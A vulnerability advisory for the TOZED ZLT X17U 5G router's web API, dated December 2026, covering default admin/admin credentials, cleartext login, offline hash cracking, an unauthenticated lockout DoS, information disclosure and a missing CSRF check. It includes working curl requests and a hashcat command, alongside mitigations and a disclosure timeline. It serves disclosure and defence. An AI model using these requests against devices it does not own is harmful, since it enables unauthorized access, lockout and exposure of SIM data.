# ZLT X17U (TOZED) web management interface - security advisory

- **Advisory ID:** XSN-ZLTX17U-2026-001
- **Published:** 2026-12-25
- **Author / credit:** XsanLahci
- **Vendor:** TOZED (Tozed Kangwei)
- **Product:** ZLT X17U 5G ODU (aera WebUI)
- **Affected version:** firmware 57.3.6 (reported by the device as `fake_version`),
  IDU firmware 1.2.7, hardware 01090, aeraId `IO260027`; PCD/Claro-branded
  variant observed
- **Endpoint:** `POST /cgi-bin/http.cgi` (JSON API, commands identified by UUID)
- **Tested on:** a device owned by the author, LAN only
- **VulDB submissions:** pending (see "Disclosure timeline")

## Summary

| ID | Issue | CWE | CVSS 3.1 |
|---|---|---|---|
| VAPT-07 | Default administrative credentials `admin/admin`, no forced change | CWE-1392 / CWE-521 | 8.8 |
| VAPT-01 | Login hash and session id transmitted over cleartext HTTP | CWE-319 | 8.1 |
| VAPT-02 | Public challenge token used as SHA-256 salt -> offline password recovery | CWE-916 / CWE-759 | 6.8 |
| VAPT-03 | Unauthenticated login attempts lock the admin account (DoS) | CWE-307 | 6.5 |
| VAPT-04 | Unauthenticated device information and SIM PIN/PUK state disclosure | CWE-200 / CWE-284 | 4.3 |
| VAPT-05 | Unauthenticated UI language change (missing authorization/CSRF) | CWE-862 / CWE-352 | 4.3 |

All issues were reproduced against firmware 57.3.6. No pre-authentication RCE or
authentication bypass was found. VAPT-06 (the login endpoint returns
`success:true` on failed authentication and relies on `login_fail` fields) is an
API semantics issue and is not listed as a standalone vulnerability.

## Authentication flow (context)

1. `GET /cgi-bin/http.cgi` with cmd 232
   (UUID `3830c61a-620d-47da-ae47-33d8401401c4`) is available without
   authentication and returns a 32-hex `token`.
2. The client computes `passwd = SHA-256(token + password)`.
3. `POST /cgi-bin/http.cgi` with cmd 100
   (UUID `d2aa9843-494b-4947-9621-a46ec652ecd9`) carries
   `{username, passwd, token:"", sessionId:""}`.
4. A successful login returns `AUTH: AUTH` and a `sessionId` that is used in the
   body of every subsequent API call.

## VAPT-07 - Default credentials admin/admin (CVSS 8.8)

The login accepts `admin / admin`. The response is
`{"success":true,"cmd":100,"user_level":"3","AUTH":"AUTH","sessionId":"..."}`.
The CONFIG command (cmd 1003) reports `account_level: 3`, `prohibit_edit` empty,
`first_login_flag: 0`, and empty `need_change_user_pwd` / `need_change_root_pwd`:
the device does not require a password change before granting an administrator
session.

With this session the following commands are readable: cmd 1003 (CONFIG),
cmd 1001 (board/firmware/IMSI/IMEI/ICCID/serial), cmd 1000 (DHCP clients),
cmd 211 and cmd 2 (Wi-Fi SSID/PSK), cmd 1002 (radio metrics). Level 3 is not a
full super-admin account: cmd 180/522 (config export) and cmd 98 (change
username) return `LIMITED_ACCESS`, and `/#/atCommand` redirects to `/#/home`.

```bash
# 1) challenge
curl -s http://192.168.0.1/cgi-bin/http.cgi -H 'Content-Type: application/json' \
  --data-raw '{"cmd":"3830c61a-620d-47da-ae47-33d8401401c4","method":"GET","sessionId":""}'
# 2) passwd = SHA-256(token + "admin")
curl -s http://192.168.0.1/cgi-bin/http.cgi \
  -H 'Content-Type: application/json;charset=UTF-8' \
  --data-raw '{"username":"admin","passwd":"<sha256(token+admin)>","token":"","sessionId":"","cmd":"d2aa9843-494b-4947-9621-a46ec652ecd9","method":"POST"}'
# -> AUTH: AUTH, user_level 3, sessionId
```

Note: `admin/admin` is a documented generic ZLT default; the issue reported here
is that this firmware neither forces nor prompts a change and grants an
authenticated administrator session out of the box.

## VAPT-01 - Cleartext HTTP (CVSS 8.1)

HTTP is served on port 80 with no redirect to HTTPS, although 443 is open. The
login hash and the `sessionId` are transmitted in clear text. An attacker on the
LAN can capture the session id and reuse it, or keep the hash for offline
recovery.

```bash
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' http://192.168.0.1/
# 200 (no redirect)
curl -sk -o /dev/null -w '%{http_code}\n' https://192.168.0.1/
# 200
```

## VAPT-02 - Offline password recovery (CVSS 6.8)

The token from cmd 232 is public and used as the only salt of a single SHA-256.
A captured login exchange yields both the salt and the hash; guesses can be
tested offline with `hashcat -m 1420` (`sha256($salt.$pass)`) without touching the
device, so the 3-attempt / 300-second lockout does not apply.

Synthetic example (token `00112233445566778899aabbccddeeff`, password `admin`):

```bash
hashcat -m 1420 -a 0 \
  eef4608ac2410657837bde9518e7a2066e6348a8d303bfa6f4f9d8f6c7d9376d:00112233445566778899aabbccddeeff \
  wordlist.txt --potfile-disable
# eef4608a...:00112233445566778899aabbccddeeff:admin
```

The companion scripts `vapt02_capture.py` (capture token + hash, log out) and
`vapt02_crack.py` (offline recovery with Python or hashcat) reproduce the step.
Live test on firmware 57.3.6 recovered the configured credential from a captured
exchange.

## VAPT-03 - Admin lockout denial of service (CVSS 6.5)

One failed login returns `login_fail: fail` with `login_time: 300`; subsequent
attempts return `login_fail2: fail` and a countdown (300, 241, 127, 50). All
admin logins are refused until the timer expires. No authentication is required.
Sending one request per countdown keeps the administrator locked out. Whether
the lockout is global or per source IP was not verified.

```bash
curl -s http://192.168.0.1/cgi-bin/http.cgi \
  -H 'Content-Type: application/json;charset=UTF-8' \
  --data-raw '{"username":"admin","passwd":"<random 64-hex>","token":"","sessionId":"","cmd":"d2aa9843-494b-4947-9621-a46ec652ecd9","method":"POST"}'
# {"success":true,"cmd":100,"login_times":"3","login_fail":"fail","login_time":"300"}
```

## VAPT-04 - Unauthenticated information disclosure (CVSS 4.3)

- cmd 1008 (UUID `9f2861ee-baf8-4038-bab6-774ad4e930b0`) returns `board_type`
  (`ZLT X17U`), `fake_version` (`57.3.6`), `aeraId`, `domain`, `domain_value`,
  a feature bitmask and language settings with an empty `sessionId`.
- cmd 134 (UUID `39f661fa-f09d-45c7-a6bb-5525b1d4ef0c`) returns SIM lock state:
  `pin_left_times`, `puk_left_times`, `lock_pin_flag`, `lock_puk_flag`,
  `lock_pin_switch` with an empty `sessionId`.

```bash
curl -s http://192.168.0.1/cgi-bin/http.cgi -H 'Content-Type: application/json' \
  --data-raw '{"cmd":"9f2861ee-baf8-4038-bab6-774ad4e930b0","method":"GET","sessionId":""}'
# {"success":true,"cmd":1008,"board_type":"ZLT X17U","fake_version":"57.3.6","aeraId":"IO260027",...}

curl -s http://192.168.0.1/cgi-bin/http.cgi -H 'Content-Type: application/json' \
  --data-raw '{"cmd":"39f661fa-f09d-45c7-a6bb-5525b1d4ef0c","method":"GET","sessionId":""}'
# {"success":true,"cmd":134,"pin_left_times":"3","puk_left_times":"10",...}
```

## VAPT-05 - Unauthenticated language change (CVSS 4.3)

cmd 97 (UUID `63aecc1f-613a-4d86-b1d0-02383085b02c`) accepts a POST with an empty
`sessionId` and no CSRF token, returns success and persistently changes the UI
language (`en` -> `id` was verified and restored). Other POST commands without a
CSRF token return `{"success":false,"cmd":51,"message":"Invalid CSRF Token"}`,
showing the check is not applied uniformly.

```bash
curl -s http://192.168.0.1/cgi-bin/http.cgi -H 'Content-Type: application/json' \
  --data-raw '{"cmd":"63aecc1f-613a-4d86-b1d0-02383085b02c","method":"POST","sessionId":"","languageSelect":"ID"}'
# {"success":true,"cmd":97,"message":""}
```

## Mitigation

- Force a unique per-device administrator password and a password change on
  first login (`first_login_flag`/`need_change_user_pwd` enforced server-side).
- Serve the management UI over HTTPS only and redirect/close HTTP management.
- Replace the client-side SHA-256 challenge with a server-side, single-use nonce
  and a memory-hard password KDF; never expose the nonce before authentication.
- Require authentication and CSRF tokens for every command, including cmd 97.
- Use per-IP rate limiting with backoff instead of an account-wide lockout.
- Redact device/SIM data on pre-login responses (cmd 1008/134).

## Disclosure timeline

- 2026-12-25: findings reproduced on firmware 57.3.6; advisory prepared.
- 2026-12-25: vendor contact / VulDB submission (to be completed).
- 2026-12-25: public advisory published (this document).
- CVE IDs: pending.

## Notes

- The author tested only a device they own, over the LAN, without changing any
  persistent configuration (the UI language was changed and restored; sessions
  were logged out).
- The private report contains device-identifying values (IMSI/IMEI/ICCID/PSK)
  and is not published. The PoC values in this advisory are redacted or
  synthetic.
- `admin/admin` is a widely documented ZLT default; see the vendor/CNA
  discussion of CNA rule 4.1.3 (insecure default configuration).
- Credit: XsanLahci.
